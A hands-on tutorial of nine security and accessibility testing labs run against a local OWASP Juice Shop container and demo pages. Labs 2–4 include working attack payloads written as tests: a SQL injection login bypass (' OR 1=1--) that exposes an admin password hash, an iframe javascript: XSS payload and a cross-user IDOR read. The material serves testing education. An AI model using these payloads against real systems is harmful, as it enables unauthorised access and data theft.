# Security and accessibility testing: labs

> Nine hands-on drills: prove real security bugs in OWASP Juice Shop running locally, run a ZAP baseline and a dependency scan, then catch accessibility issues with axe-core, keyboard tests and ARIA snapshots. Targets `[2-4]` most.

**Tested with:** Node 26.7.0, npm 11.19.0, `@playwright/test` 1.65.2 (Chromium), `@axe-core/playwright` 4.14.1, `tsx` 4.23.15, Docker 29.5.2, `bkimminich/juice-shop` 20.5.0, `ghcr.io/zaproxy/zaproxy:stable` (pulled December 2026), on macOS (arm64), December 2026. Every **Verify** block is real output from that setup. Basket IDs, timings and scanner findings will differ on your machine and with newer versions.

**Docker required** for Labs 1–4 and 8. Labs 5–7 and 9 need only Node.

**The legal line.** Labs 1–4 and 8 send attack payloads and scans. Point them only at the Juice Shop container on your own machine. Never at the public practice sites, a work system or anything you do not own. Labs 5–7 only read pages, which is fine on the public practice sites.

---

## Shared setup (do this once)

```bash
mkdir sec-a11y-lab && cd sec-a11y-lab
npm init -y
npm install -D @playwright/test @axe-core/playwright typescript tsx
npx playwright install chromium
mkdir -p tests fixtures
```

`playwright.config.ts`:

```ts
import { defineConfig, devices } from '@playwright/test';

export default defineConfig({
  testDir: './tests',
  reporter: [['list']],
  use: { trace: 'retain-on-failure' },
  projects: [{ name: 'chromium', use: { ...devices['Desktop Chrome'] } }],
});
```

Start Juice Shop (Labs 1–4 and 8). Binding to `127.0.0.1` keeps it off your network: it is deliberately vulnerable.

```bash
docker run -d --rm --name juice-shop -p 127.0.0.1:3000:3000 bkimminich/juice-shop
until curl -s -o /dev/null http://127.0.0.1:3000/; do sleep 2; done; echo up
```

Stop it when you are done with `docker stop juice-shop` (the `--rm` flag removes the container).

`tests/juice-helpers.ts` (used by Labs 2–4):

```ts
// Helpers for tests that run ONLY against OWASP Juice Shop on your own machine.
import { expect, APIRequestContext } from '@playwright/test';

export const BASE = process.env.JUICE_URL ?? 'http://127.0.0.1:3000';

// Registers a fresh customer and logs in. Returns the JWT and the user's basket id.
export async function newUser(api: APIRequestContext) {
  const email = `qa-${Date.now()}-${Math.floor(Math.random() * 1e6)}@example.com`;
  const password = 'Test-Passw0rd!';
  const reg = await api.post(`${BASE}/api/Users`, {
    data: { email, password, passwordRepeat: password, securityQuestion: { id: 1 }, securityAnswer: 'blue' },
  });
  expect(reg.status()).toBe(201);
  const login = await api.post(`${BASE}/rest/user/login`, { data: { email, password } });
  expect(login.status()).toBe(200);
  const { authentication } = await login.json();
  return { email, token: authentication.token as string, basketId: authentication.bid as number };
}
```

---

## Lab 1: Recon Juice Shop with curl (Docker required) `[0-2]`

**Goal.** Read what a server tells you before you attack anything: headers, error codes and exposed paths. These are the passive checks you can run anywhere.

**Setup.** Juice Shop running as above.

**Steps.**
1. List the security headers:
   ```bash
   curl -sI http://127.0.0.1:3000/ | grep -iE '^(content-security-policy|x-frame-options|x-content-type-options|strict-transport-security|access-control-allow-origin|referrer-policy|permissions-policy)'
   ```
2. Call a protected API with no token:
   ```bash
   curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:3000/rest/basket/1
   ```
3. Look for a path that should not be public:
   ```bash
   curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:3000/ftp/
   ```
4. For each finding, write one line: what you saw, which OWASP Top 10:2025 category, how bad you think it is.

**Verify.**
```text
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Permissions-Policy: payment=(self)
401
200
```
No `Content-Security-Policy` and no `Strict-Transport-Security` (HSTS only makes sense over HTTPS, so its absence on `http://localhost` is expected). `Access-Control-Allow-Origin: *` and a browsable `/ftp/` directory listing are A02 Security Misconfiguration findings.

**Break it.** Run step 1 against `https://demo.playwright.dev/todomvc/` (reading headers is passive and fine). Compare which headers a static demo site sends. Then ask yourself: if a CDN change dropped `X-Frame-Options` tomorrow, which test would notice? Lab 2 answers that.

---

## Lab 2: Authentication and session tests as API tests (Docker required) `[2-4]`

**Goal.** Turn three auth checks into automated tests: headers present, no token means 401, a tampered token means 401.

**Setup.** Juice Shop running. `tests/juice-helpers.ts` from shared setup.

**Steps.**
1. Create `tests/js-auth.spec.ts`:
   ```ts
import { test, expect } from '@playwright/test';
import { BASE, newUser } from './juice-helpers';

test('security headers on the home page', async ({ request }) => {
  const res = await request.get(`${BASE}/`);
  const h = res.headers();
  console.log('x-content-type-options      =', h['x-content-type-options']);
  console.log('x-frame-options             =', h['x-frame-options']);
  console.log('content-security-policy     =', h['content-security-policy'] ?? '(missing)');
  console.log('access-control-allow-origin =', h['access-control-allow-origin']);
  expect(h['x-content-type-options']).toBe('nosniff');
  expect(h['x-frame-options']).toBeDefined();
});

test('API rejects a request with no token', async ({ request }) => {
  const res = await request.get(`${BASE}/rest/basket/1`);
  console.log('no-token basket status =', res.status());
  expect(res.status()).toBe(401);
});

test('API rejects a tampered token', async ({ request }) => {
  const u = await newUser(request);
  const ok = await request.get(`${BASE}/rest/basket/${u.basketId}`, {
    headers: { Authorization: `Bearer ${u.token}` },
  });
  // Change one character in the middle of the signature. (The last character
  // can hold padding bits, so changing it may not change the signature at all.)
  const i = u.token.length - 10;
  const tampered = u.token.slice(0, i) + (u.token[i] === 'A' ? 'B' : 'A') + u.token.slice(i + 1);
  const bad = await request.get(`${BASE}/rest/basket/${u.basketId}`, {
    headers: { Authorization: `Bearer ${tampered}` },
  });
  console.log('valid token =', ok.status(), '| tampered token =', bad.status());
  expect(ok.status()).toBe(200);
  expect(bad.status()).toBe(401);
});
   ```
2. Run it: `npx playwright test tests/js-auth.spec.ts`
3. Decode the payload of a Juice Shop token and read it:
   ```bash
   TOKEN=$(curl -s -X POST -H 'Content-Type: application/json' -d "{\"email\":\"' OR 1=1--\",\"password\":\"x\"}" http://127.0.0.1:3000/rest/user/login | python3 -c 'import json,sys;print(json.load(sys.stdin)["authentication"]["token"])')
   echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | head -c 150; echo
   ```
   The output begins `{"data":{"id":1,"username":"","email":"admin@juice-sh.op","password":"0192023a7bbd73250516f069df18b500","role":"admin"` and continues with more fields. The token carries the user's password hash in readable form: a second finding (A04 Cryptographic Failures). JWT payloads are encoded, not encrypted.
4. Read the code for the tampered token: why change a middle character, not the last one? (A JWT signature is base64url. The final character can carry unused padding bits, so swapping it can leave the decoded signature unchanged and give a false "accepted".)

**Verify.**
```text
Running 3 tests using 1 worker
x-content-type-options      = nosniff
x-frame-options             = SAMEORIGIN
content-security-policy     = (missing)
access-control-allow-origin = *
  ✓  1 [chromium] › tests/js-auth.spec.ts:4:1 › security headers on the home page
no-token basket status = 401
  ✓  2 [chromium] › tests/js-auth.spec.ts:15:1 › API rejects a request with no token
valid token = 200 | tampered token = 401
  ✓  3 [chromium] › tests/js-auth.spec.ts:21:1 › API rejects a tampered token
  3 passed
```

**Break it.** Add `expect(h['content-security-policy']).toBeDefined();` to the headers test and run again. It fails with `Error: expect(received).toBeDefined()` / `Received: undefined`, which is correct: Juice Shop has no CSP. This is how you turn a scanner finding into a regression test that stays red until the team fixes it (or marks it `test.fail()` with a ticket link).

---

## Lab 3: Prove an IDOR with two users (Docker required) `[2-4]`

**Goal.** Find broken access control the way a QA engineer does: two accounts of the same role, one reads the other's object.

**Setup.** Juice Shop running. `tests/juice-helpers.ts` from shared setup.

**Steps.**
1. Create `tests/js-idor.spec.ts`:
   ```ts
import { test, expect } from '@playwright/test';
import { BASE, newUser } from './juice-helpers';

test('IDOR: customer A reads customer B basket', async ({ request }) => {
  const a = await newUser(request);
  const b = await newUser(request);

  const own = await request.get(`${BASE}/rest/basket/${a.basketId}`, {
    headers: { Authorization: `Bearer ${a.token}` },
  });
  const other = await request.get(`${BASE}/rest/basket/${b.basketId}`, {
    headers: { Authorization: `Bearer ${a.token}` },
  });
  console.log(`A (basket ${a.basketId}) reads own basket   -> HTTP ${own.status()}`);
  console.log(`A (basket ${a.basketId}) reads B basket ${b.basketId} -> HTTP ${other.status()}`);

  expect(own.status()).toBe(200);
  // What a secure API must do. Juice Shop fails this on purpose.
  expect([403, 404]).toContain(other.status());
});
   ```
2. Run it: `npx playwright test tests/js-idor.spec.ts`
3. The test is written the way a secure API should behave, so it **fails** on Juice Shop. A failing test here is the finding.
4. Write the bug report: title, two-account steps, expected 403/404, actual 200, OWASP A01:2025.

**Verify.** Basket numbers depend on how many users exist; the shape is what matters.
```text
A (basket 19) reads own basket   -> HTTP 200
A (basket 19) reads B basket 21 -> HTTP 200
  ✘  1 [chromium] › tests/js-idor.spec.ts:4:1 › IDOR: customer A reads customer B basket
    Error: expect(received).toContain(expected) // indexOf

    Expected value: 200
    Received array: [403, 404]
  1 failed
```

**Break it.** Delete the `other` request, its `console.log` line and the last `expect`, so the test only checks that A can read A's own basket. Run it again. Expected:
```text
A (basket 23) reads own basket   -> HTTP 200
  ✓  1 [chromium] › tests/js-idor.spec.ts:4:1 › IDOR: customer A reads customer B basket
  1 passed
```
Green, with the same test name, and it proves nothing about access control. That is what most UI-only suites look like: they never cross users, so they can never catch an IDOR. When you review someone else's access-control test, check that it actually uses one user's token on another user's object.

---

## Lab 4: SQL injection and XSS in a safe lab (Docker required) `[0-2]` to `[2-4]`

**Goal.** See the two classic injection bugs happen, so you can explain them, and learn why a payload that "does nothing" does not prove safety.

**Setup.** Juice Shop running. `tests/juice-helpers.ts` from shared setup.

**Steps.**
1. Create `tests/js-injection.spec.ts`:
   ```ts
import { test, expect } from '@playwright/test';
import { BASE } from './juice-helpers';

test('SQL injection in login logs in without a password', async ({ request }) => {
  const res = await request.post(`${BASE}/rest/user/login`, {
    data: { email: "' OR 1=1--", password: 'anything' },
  });
  console.log('status =', res.status());
  // Proves the bug: a secure app returns 401 here.
  expect(res.status()).toBe(200);
  const body = await res.json();
  console.log('logged in as =', body.authentication.umail);
});

test('DOM XSS in the search box runs script', async ({ page }) => {
  let alertText = '';
  page.on('dialog', async (d) => {
    alertText = d.message();
    await d.dismiss();
  });
  const payload = encodeURIComponent('<iframe src="javascript:alert(`xss`)">');
  await page.goto(`${BASE}/#/search?q=${payload}`);
  await expect.poll(() => alertText, { timeout: 10_000 }).toBe('xss');
  console.log('alert fired with text =', alertText);
});
   ```
2. Run it: `npx playwright test tests/js-injection.spec.ts`
3. Explain to yourself why `' OR 1=1--` logs in as the first user (see [concepts.md](concepts.md) section 6), and why the iframe's `javascript:` URL runs.

**Verify.**
```text
status = 200
logged in as = admin@juice-sh.op
  ✓  1 [chromium] › tests/js-injection.spec.ts:4:1 › SQL injection in login logs in without a password
alert fired with text = xss
  ✓  2 [chromium] › tests/js-injection.spec.ts:15:1 › DOM XSS in the search box runs script
  2 passed
```

**Break it.**
1. Replace the SQLi email with `'nobody@example.com'`. Expected: `status = 401` and the test fails with `Expected: 200 / Received: 401`. That is the normal behaviour a secure login gives for *every* input.
2. Replace the XSS payload with `<script>alert(`xss`)</script>`. The test fails after 10 s with `Expected: "xss" / Received: ""`. The page is still vulnerable: browsers do not run `<script>` tags inserted through `innerHTML`, but they do run the iframe payload. One harmless-looking result does not mean the field is safe; this is why scanners and payload lists try many contexts.

---

## Lab 5: An axe-core gate on a local page `[2-4]`

**Goal.** Fail a test on serious and critical WCAG A/AA violations, then see what axe does not catch.

**Setup.** No Docker. Two fixture pages.

`fixtures/signup.html` (deliberately broken):
```html
<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>ShopLite sign up</title>
<style>
  .hint { color: #999; background: #fff; }
  .fake-btn { display: inline-block; padding: 8px; background: #0a58ca; color: #fff; cursor: pointer; }
</style></head>
<body>
<main>
  <h1>Create your ShopLite account</h1>
  <img src="logo.png">
  <p class="hint">Passwords need 12 characters.</p>
  <input id="email" type="email" placeholder="">
  <div class="fake-btn" onclick="alert('sent')">Sign up</div>
</main>
</body>
</html>
```

`fixtures/signup-fixed.html`:
```html
<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>ShopLite sign up</title>
<style>
  .hint { color: #595959; background: #fff; }
</style></head>
<body>
<main>
  <h1>Create your ShopLite account</h1>
  <img src="logo.png" alt="ShopLite">
  <p class="hint" id="pw-hint">Passwords need 12 characters.</p>
  <label for="email">Email</label>
  <input id="email" type="email" autocomplete="email">
  <button type="button" onclick="alert('sent')">Sign up</button>
</main>
</body>
</html>
```

**Steps.**
1. Create `tests/a11y-gate.spec.ts`:
   ```ts
import { test, expect } from '@playwright/test';
import AxeBuilder from '@axe-core/playwright';
import path from 'node:path';

const fixture = process.env.PAGE ?? 'signup.html';
const url = 'file://' + path.resolve(__dirname, '..', 'fixtures', fixture);

test('no serious or critical WCAG A/AA violations', async ({ page }) => {
  await page.goto(url);
  const results = await new AxeBuilder({ page })
    .withTags(['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa'])
    .analyze();

  const blocking = results.violations
    .filter((v) => v.impact === 'serious' || v.impact === 'critical')
    .map((v) => `${v.id} (${v.impact}): ${v.nodes.map((n) => n.target.join(' ')).join(', ')}`);

  expect(blocking, blocking.join('\n')).toEqual([]);
});
   ```
2. Run against the broken page: `npx playwright test tests/a11y-gate.spec.ts`
3. Run against the fixed page: `PAGE=signup-fixed.html npx playwright test tests/a11y-gate.spec.ts`
4. Compare the broken page's list with what you can see is wrong by reading the HTML. Which problem did axe not report?

**Verify.** Broken page:
```text
  ✘  1 [chromium] › tests/a11y-gate.spec.ts:8:1 › no serious or critical WCAG A/AA violations
    Error: color-contrast (serious): p
    image-alt (critical): img
    label (critical): #email
  1 failed
```
Fixed page:
```text
  ✓  1 [chromium] › tests/a11y-gate.spec.ts:8:1 › no serious or critical WCAG A/AA violations
  1 passed
```
axe did **not** report the `<div onclick>` "Sign up" button, which a keyboard user cannot reach. Lab 6 catches it.

**Break it.** In a copy of `signup-fixed.html`, change `#595959` back to `#999999` and run the gate on it. Expected: `Error: color-contrast (serious): #pw-hint`. A design-token change can reintroduce a contrast failure without anyone touching the markup.

---

## Lab 6: Keyboard-only test and a contrast calculator `[0-2]` to `[2-4]`

**Goal.** Automate the keyboard path for a form, and compute WCAG contrast ratios yourself.

**Setup.** Fixtures from Lab 5.

**Steps.**
1. Create `tests/keyboard.spec.ts`:
   ```ts
import { test, expect } from '@playwright/test';
import path from 'node:path';

const fixture = process.env.PAGE ?? 'signup-fixed.html';
const url = 'file://' + path.resolve(__dirname, '..', 'fixtures', fixture);

test('sign up works with the keyboard only', async ({ page }) => {
  await page.goto(url);
  let dialogSeen = false;
  page.on('dialog', async (d) => { dialogSeen = true; await d.dismiss(); });

  await page.keyboard.press('Tab');               // first stop: email field
  await expect(page.locator('#email')).toBeFocused();
  await page.keyboard.type('ana@example.com');

  await page.keyboard.press('Tab');               // second stop: the Sign up control
  await expect(page.getByRole('button', { name: 'Sign up' })).toBeFocused();
  await page.keyboard.press('Enter');
  await expect.poll(() => dialogSeen).toBe(true);
});

test('saucedemo login with keyboard only', async ({ page }) => {
  await page.goto('https://www.saucedemo.com/');
  await page.keyboard.press('Tab');
  await expect(page.getByPlaceholder('Username')).toBeFocused();
  await page.keyboard.type('standard_user');
  await page.keyboard.press('Tab');
  await page.keyboard.type('secret_sauce');
  await page.keyboard.press('Enter');
  await expect(page).toHaveURL(/inventory\.html/);
});
   ```
2. Run it: `npx playwright test tests/keyboard.spec.ts`
3. Create `contrast.ts`:
   ```ts
// WCAG 2.x contrast ratio between two hex colours, e.g. npx tsx contrast.ts '#999999' '#ffffff'
function channel(c: number): number {
  const s = c / 255;
  return s <= 0.04045 ? s / 12.92 : Math.pow((s + 0.055) / 1.055, 2.4);
}
function luminance(hex: string): number {
  const n = parseInt(hex.replace('#', ''), 16);
  const r = (n >> 16) & 255, g = (n >> 8) & 255, b = n & 255;
  return 0.2126 * channel(r) + 0.7152 * channel(g) + 0.0722 * channel(b);
}
function ratio(fg: string, bg: string): number {
  const [a, b] = [luminance(fg), luminance(bg)].sort((x, y) => y - x);
  return (a + 0.05) / (b + 0.05);
}
const [fg = '#999999', bg = '#ffffff'] = process.argv.slice(2);
const r = ratio(fg, bg);
console.log(`${fg} on ${bg}: ${r.toFixed(2)}:1`);
console.log(`AA normal text (4.5:1): ${r >= 4.5 ? 'pass' : 'FAIL'}`);
console.log(`AA large text  (3:1):   ${r >= 3 ? 'pass' : 'FAIL'}`);
console.log(`AAA normal text (7:1):  ${r >= 7 ? 'pass' : 'FAIL'}`);
   ```
4. Run it for three greys: `npx tsx contrast.ts '#999999' '#ffffff'`, then `'#767676'`, then `'#595959'`.

**Verify.** Keyboard tests:
```text
  ✓  1 [chromium] › tests/keyboard.spec.ts:7:1 › sign up works with the keyboard only
  ✓  2 [chromium] › tests/keyboard.spec.ts:22:1 › saucedemo login with keyboard only
  2 passed
```
Contrast:
```text
#999999 on #ffffff: 2.85:1
AA normal text (4.5:1): FAIL
AA large text  (3:1):   FAIL
AAA normal text (7:1):  FAIL
#767676 on #ffffff: 4.54:1
AA normal text (4.5:1): pass
AA large text  (3:1):   pass
AAA normal text (7:1):  FAIL
#595959 on #ffffff: 7.00:1
AA normal text (4.5:1): pass
AA large text  (3:1):   pass
AAA normal text (7:1):  pass
```

**Break it.** Run the keyboard test against the broken page: `PAGE=signup.html npx playwright test tests/keyboard.spec.ts -g 'sign up'`. Expected:
```text
  ✘  1 [chromium] › tests/keyboard.spec.ts:7:1 › sign up works with the keyboard only
    Error: expect(locator).toBeFocused() failed
    Locator: getByRole('button', { name: 'Sign up' })
    Expected: focused
    Error: element(s) not found
```
The `<div>` has no button role and is not focusable. axe passed it in Lab 5; one keyboard test caught it.

---

## Lab 7: axe report on demo sites and an ARIA snapshot `[0-2]` to `[2-4]`

**Goal.** Run a report-only axe scan on real pages, then lock down a component's accessibility tree with `toMatchAriaSnapshot`.

**Setup.** No Docker. Internet access to the public practice sites (scanning with axe only reads the page).

**Steps.**
1. Create `tests/a11y-scan.spec.ts`:
   ```ts
import { test } from '@playwright/test';
import AxeBuilder from '@axe-core/playwright';

const WCAG_AA = ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa'];

const pages = [
  'https://demo.playwright.dev/todomvc/',
  'https://www.saucedemo.com/',
  'https://the-internet.herokuapp.com/login',
];

for (const url of pages) {
  test(`axe report: ${url}`, async ({ page }, testInfo) => {
    await page.goto(url);
    const results = await new AxeBuilder({ page }).withTags(WCAG_AA).analyze();

    // Print a short summary so you can read it in the terminal.
    for (const v of results.violations) {
      console.log(`${url} | ${v.id} | ${v.impact} | ${v.nodes.length} node(s)`);
    }
    await testInfo.attach('axe-results.json', {
      body: JSON.stringify(results, null, 2),
      contentType: 'application/json',
    });
    // Report-only: this test records findings and never fails on them.
  });
}
   ```
2. Run it: `npx playwright test tests/a11y-scan.spec.ts`, then open the attachments with `npx playwright show-report` if you switch the reporter to `html`.
3. Create `tests/aria.spec.ts`:
   ```ts
import { test, expect } from '@playwright/test';

test('todomvc exposes the right roles and names', async ({ page }) => {
  await page.goto('https://demo.playwright.dev/todomvc/');
  const input = page.getByRole('textbox', { name: 'What needs to be done?' });
  await input.fill('Buy milk');
  await input.press('Enter');

  await expect(page.locator('body')).toMatchAriaSnapshot(`
    - heading "todos" [level=1]
    - textbox "What needs to be done?"
    - list:
      - listitem:
        - checkbox "Toggle Todo"
        - text: Buy milk
  `);
});
   ```
4. Run it: `npx playwright test tests/aria.spec.ts`

**Verify.** On the date tested, only the TodoMVC demo had a WCAG A/AA violation (these sites change, so your list may differ):
```text
https://demo.playwright.dev/todomvc/ | color-contrast | serious | 4 node(s)
  ✓  1 [chromium] › tests/a11y-scan.spec.ts:13:3 › axe report: https://demo.playwright.dev/todomvc/
  ✓  2 [chromium] › tests/a11y-scan.spec.ts:13:3 › axe report: https://www.saucedemo.com/
  ✓  3 [chromium] › tests/a11y-scan.spec.ts:13:3 › axe report: https://the-internet.herokuapp.com/login
  3 passed
```
ARIA snapshot:
```text
  ✓  1 [chromium] › tests/aria.spec.ts:3:1 › todomvc exposes the right roles and names
  1 passed
```

**Break it.**
1. Remove `.withTags(WCAG_AA)` and run the scan again. Best-practice rules appear. On the date tested: TodoMVC added `landmark-one-main` and `region`; saucedemo added `page-has-heading-one` and `region`; the-internet added `heading-order`, `page-has-heading-one` and `region`. These are useful but are not WCAG failures, so do not gate a build on them without agreeing that with the team.
2. In `aria.spec.ts`, change `checkbox "Toggle Todo"` to `checkbox "Toggle todo item"`. The test fails with a diff of the real tree, which includes `checkbox "❯Mark all as complete"`. That decorative arrow is part of the accessible name a screen reader reads, and no axe rule flags it. Only a human reading the tree notices.
3. Notice saucedemo's login fields have a placeholder but no `<label>`. axe accepts the placeholder as an accessible name, so the scan is clean. A human reviewer would still flag it: the hint disappears as soon as the user types.

---

## Lab 8: ZAP baseline scan (Docker required) `[2-4]`

**Goal.** Run the passive ZAP baseline the way CI would, read the report, and make one rule gate the build.

**Setup.** Juice Shop running from shared setup. Put ZAP and Juice Shop on one Docker network so ZAP can reach it by name:
```bash
docker network create zapnet
docker network connect zapnet juice-shop
```
Run the scan from a folder under your home directory. On macOS, Docker Desktop could not write the report into a folder under `/private/tmp` in testing (`AccessDeniedException`), while a folder under the home directory worked.

**Steps.**
1. Run the baseline (passive rules only, spiders for about a minute):
   ```bash
   docker run --rm --network zapnet -v "$(pwd):/zap/wrk:rw" -t ghcr.io/zaproxy/zaproxy:stable \
     zap-baseline.py -t http://juice-shop:3000 -r baseline.html -J baseline.json
   echo "exit=$?"
   ```
2. Open `baseline.html` in a browser. For each warning, decide: real issue, accepted risk, or false positive?
3. List the alerts from the JSON report:
   ```bash
   python3 -c "import json; d=json.load(open('baseline.json')); [print(a['pluginid'], a['riskdesc'], a['name']) for s in d['site'] for a in s['alerts']]"
   ```

**Verify.**
```text
WARN-NEW: Content Security Policy (CSP) Header Not Set [10038] x 5
WARN-NEW: Storable and Cacheable Content [10049] x 6
WARN-NEW: Cross-Domain Misconfiguration [10098] x 5
WARN-NEW: Modern Web Application [10109] x 5
WARN-NEW: Dangerous JS Functions [10110] x 2
WARN-NEW: Cross-Origin-Embedder-Policy Header Missing or Invalid [90004] x 10
FAIL-NEW: 0	FAIL-INPROG: 0	WARN-NEW: 6	WARN-INPROG: 0	INFO: 0	IGNORE: 0	PASS: 62
exit=2
```
Exit code `2` means "warnings, no failures". The JSON listing starts with `10038 Medium (High) Content Security Policy (CSP) Header Not Set`.

Notice what is **missing**: no SQL injection, no XSS, no IDOR, although Labs 3 and 4 proved all three. A passive scan only reads responses.

**Break it.** Make the missing CSP a build-breaking failure and silence one noisy rule. Create `zap-rules.tsv` (fields separated by a tab):
```bash
printf '10038\tFAIL\t(Content Security Policy Header Not Set)\n10049\tIGNORE\t(Storable and Cacheable Content)\n' > zap-rules.tsv
docker run --rm --network zapnet -v "$(pwd):/zap/wrk:rw" -t ghcr.io/zaproxy/zaproxy:stable \
  zap-baseline.py -t http://juice-shop:3000 -c zap-rules.tsv
echo "exit=$?"
```
Expected:
```text
IGNORE: Storable and Cacheable Content [10049] x 6
FAIL-NEW: Content Security Policy (CSP) Header Not Set [10038] x 5
FAIL-NEW: 1	FAIL-INPROG: 0	WARN-NEW: 4	WARN-INPROG: 0	INFO: 0	IGNORE: 1	PASS: 62
exit=1
```
Generate a full starter rules file with every rule set to WARN using `-g gen.conf`, then edit it.

Clean up: `docker stop juice-shop && docker network rm zapnet`.

---

## Lab 9: Dependency scanning with npm audit `[0-2]` to `[2-4]`

**Goal.** Read a dependency scan, and see how `--audit-level` turns it into a CI gate.

**Setup.** Your lab project from shared setup, plus a throwaway folder.

**Steps.**
1. In your lab project: `npm audit`
2. Make a throwaway project with a known-vulnerable library. `--ignore-scripts` stops install scripts from running:
   ```bash
   mkdir ../vuln-demo && cd ../vuln-demo
   npm init -y
   npm install --ignore-scripts lodash@4.17.20
   npm audit
   ```
3. Try two gate levels:
   ```bash
   npm audit --audit-level=high > /dev/null; echo "high gate exit=$?"
   npm audit --audit-level=critical > /dev/null; echo "critical gate exit=$?"
   ```

**Verify.** Lab project: `found 0 vulnerabilities`. Throwaway project (the advisory list grows over time, so yours may be longer):
```text
# npm audit report

lodash  <=4.17.23
Severity: high
Command Injection in lodash - https://github.com/advisories/GHSA-35jh-r3h4-6jhm
Regular Expression Denial of Service (ReDoS) in lodash - https://github.com/advisories/GHSA-29mw-wpgm-hmr9
lodash vulnerable to Code Injection via `_.template` imports key names - https://github.com/advisories/GHSA-r5fr-rjxr-66jc
Lodash has Prototype Pollution Vulnerability in `_.unset`, `_.omit`, and `_.pullAt` functions - https://github.com/advisories/GHSA-xxjr-mmjv-4gpg
fix available via `npm audit fix`
node_modules/lodash

1 high severity vulnerability
high gate exit=1
critical gate exit=0
```

**Break it.** In the throwaway folder run `npm audit fix`, then `npm ls lodash` and `npm audit` again. On the date tested, lodash moved to `4.18.1`, `npm audit` printed `found 0 vulnerabilities` and the high gate exited 0. (Here the fix stayed inside the same major version. When it does not, `npm audit fix` refuses and suggests `--force`, which can install breaking changes: review before using it.) Now think about the trade-off: a gate at `critical` would never have blocked this library at all. Who on your team decides the level, and who owns the exceptions?
